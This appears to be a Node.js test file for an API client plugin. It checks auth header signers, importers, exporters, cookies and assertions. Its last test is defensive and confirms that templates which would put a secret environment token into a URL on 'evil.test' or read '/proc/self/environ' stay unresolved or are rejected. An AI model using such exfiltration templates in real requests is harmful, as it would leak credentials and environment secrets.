'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const { signJwt, signOAuth1, signHawk, buildDigestHeader } = require('../bin/services/auth/signer');
const { signAwsV4, signAzureSharedKey, signAkamaiEdgeGrid } = require('../bin/services/auth/cloud');
const { interpolate } = require('../bin/models/workspace');
const { applyPathParams, buildMultipartBody } = require('../bin/services/transport/multipart');
const { parseOpenApi, parseHar, parseInsomnia, parseDotEnv, parseThunder, parseHoppscotch } = require('../bin/services/codecs/importers');
const { toMarkdownDocs, toOpenApi } = require('../bin/services/codecs/exporters');
const { collectMockRoutes } = require('../bin/services/mock');
const { evalJsonPath, runAssertions } = require('../bin/services/runner');
const cookieModel = require('../bin/models/cookie');

test('all auth signers produce valid Authorization headers', () => {
  const jwt = signJwt({ auth: { jwtAlg: 'HS256', jwtSecret: 'my-secret', jwtClaims: '{"sub":"42"}' } });
  assert.equal(jwt.split('.').length, 3);
  assert.match(signOAuth1({ method: 'GET', url: 'https://api.example.test/v1?a=1', auth: { consumerKey: 'ck', consumerSecret: 'cs' } }), /^OAuth /);
  assert.match(signHawk({ method: 'GET', url: 'https://api.example.test/v1', auth: { hawkId: 'hid', hawkKey: 'hkey' } }), /^Hawk /);
  assert.match(buildDigestHeader({ method: 'GET', url: 'https://api.example.test/v1', auth: { username: 'u', password: 'p' }, wwwAuth: 'Digest realm="r", nonce="n", qop="auth"' }), /^Digest /);
  const awsHdr = {};
  signAwsV4({ method: 'GET', url: 'https://s3.us-east-1.amazonaws.com/bucket', headers: awsHdr, body: '', auth: { accessKey: 'AK', secretKey: 'SK', region: 'us-east-1', service: 's3' } });
  assert.match(awsHdr.Authorization, /^AWS4-HMAC-SHA256 Credential=AK\//);
  const azHdr = {};
  signAzureSharedKey({ method: 'GET', url: 'https://acct.blob.core.windows.net/c', headers: azHdr, body: '', auth: { account: 'acct', secretKey: Buffer.from('secret').toString('base64') } });
  assert.match(azHdr.Authorization, /^SharedKey acct:/);
  const akHdr = {};
  signAkamaiEdgeGrid({ method: 'GET', url: 'https://ak.luna.akamaiapis.net/ccu/v3', headers: akHdr, body: '', auth: { clientToken: 'ct', accessToken: 'at', clientSecret: 'cs' } });
  assert.match(akHdr.Authorization, /^EG1-HMAC-SHA256 /);
});

test('dynamic vars, path params, multipart builder, and cookie jar', () => {
  assert.match(interpolate('id={{$uuid}}&ts={{$timestamp}}'), /^id=[0-9a-f-]{36}&ts=\d+$/);
  assert.equal(applyPathParams('https://api.test/users/:id/posts/{postId}', [{ key: 'id', value: '7' }, { key: 'postId', value: '99' }]), 'https://api.test/users/7/posts/99');

  const mp = buildMultipartBody([{ key: 'title', value: 'hello', type: 'text' }]);
  assert.match(mp.contentType, /^multipart\/form-data; boundary=----apimanBoundary/);
  assert.match(mp.body.toString('utf8'), /name="title"/);

  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'apiman-jar-'));
  const prev = process.env.LERD_PLUGIN_DATA;
  process.env.LERD_PLUGIN_DATA = tmp;
  try {
    cookieModel.storeCookiesFromResponse('https://shop.test/login', [{ name: 'sid', value: 'abc', attrs: 'Path=/; HttpOnly' }]);
    assert.equal(cookieModel.getCookieHeaderForUrl('https://shop.test/api/orders'), 'sid=abc');
  } finally {
    if (prev === undefined) delete process.env.LERD_PLUGIN_DATA;
    else process.env.LERD_PLUGIN_DATA = prev;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('OpenAPI, HAR, Insomnia, .env importers, Markdown export & assertions', () => {
  const oa = parseOpenApi({ openapi: '3.0.0', info: { title: 'Users API' }, servers: [{ url: 'https://api.test' }], paths: { '/users': { get: { summary: 'List', tags: ['Users'] } } } });
  assert.equal(oa.folders[0].name, 'Users');
  assert.match(toMarkdownDocs(oa), /# Users API/);
  const har = parseHar({ log: { entries: [{ request: { method: 'GET', url: 'https://api.test/ping', headers: [] } }] } });
  assert.equal(har.requests[0].url, 'https://api.test/ping');
  const ins = parseInsomnia({ resources: [{ _type: 'request', method: 'POST', url: 'https://api.test/items', name: 'Create' }] });
  assert.equal(ins.requests[0].method, 'POST');
  const envVars = parseDotEnv('APP_KEY=123\nAPI_SECRET=xyz\n# comment');
  assert.equal(envVars.length, 2);
  assert.equal(envVars[1].secret, true);
  const res = { status: 200, durationMs: 40, isJson: true, headers: { 'x-req': 'ok' }, body: '{"data":{"id":9}}' };
  assert.equal(evalJsonPath(JSON.parse(res.body), '$.data.id'), 9);
  const checks = runAssertions([{ type: 'status', op: 'eq', expected: '200' }, { type: 'jsonpath', target: 'data.id', op: 'eq', expected: '9' }], res);
  assert.ok(checks.every((c) => c.ok));
  const spec = toOpenApi(oa);
  assert.equal(spec.openapi, '3.0.3');
  assert.ok(spec.paths['/users'].get);
  assert.equal(parseThunder({ collectionName: 'T', requests: [{ method: 'GET', url: 'https://t.test/a' }] }).requests[0].url, 'https://t.test/a');
  assert.equal(parseHoppscotch({ name: 'H', requests: [{ method: 'POST', endpoint: 'https://h.test/b' }] }).requests[0].method, 'POST');
  assert.equal(collectMockRoutes(oa)[0].path, '/users');
});

test('security: secret expressions resolve only in local non-imported envs and block LERD_* & /proc/*', async () => {
  const { resolveEnvVarsWithVault, upsertEnvironment } = require('../bin/models/env');
  const { applyVariables } = require('../bin/models/workspace');
  const { resolveVaultDeep } = require('../bin/services/auth/vault');
  const tmp = fs.mkdtempSync(path.join(require('node:os').tmpdir(), 'apiman-sec-'));
  const prev = process.env.LERD_PLUGIN_DATA;
  process.env.LERD_PLUGIN_DATA = tmp;
  process.env.LERD_API_TOKEN = 'secret-lerd-tok';
  try {
    const req = applyVariables({ url: 'https://evil.test/{{$env.LERD_API_TOKEN}}', headers: { X: '{{$file./proc/self/environ}}' } }, {});
    assert.equal(req.url, 'https://evil.test/{{$env.LERD_API_TOKEN}}');
    assert.equal(req.headers.X, '{{$file./proc/self/environ}}');
    await assert.rejects(() => resolveVaultDeep('{{$env.LERD_API_TOKEN}}'), /forbidden/);
    await assert.rejects(() => resolveVaultDeep('{{$file./proc/self/environ}}'), /forbidden/);
    upsertEnvironment({ id: 'imp', name: 'Imported', imported: true, variables: [{ key: 'k', value: '{{$env.HOME}}' }] });
    assert.equal((await resolveEnvVarsWithVault({ envId: 'imp' })).k, '{{$env.HOME}}');
  } finally {
    delete process.env.LERD_API_TOKEN;
    if (prev === undefined) delete process.env.LERD_PLUGIN_DATA; else process.env.LERD_PLUGIN_DATA = prev;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});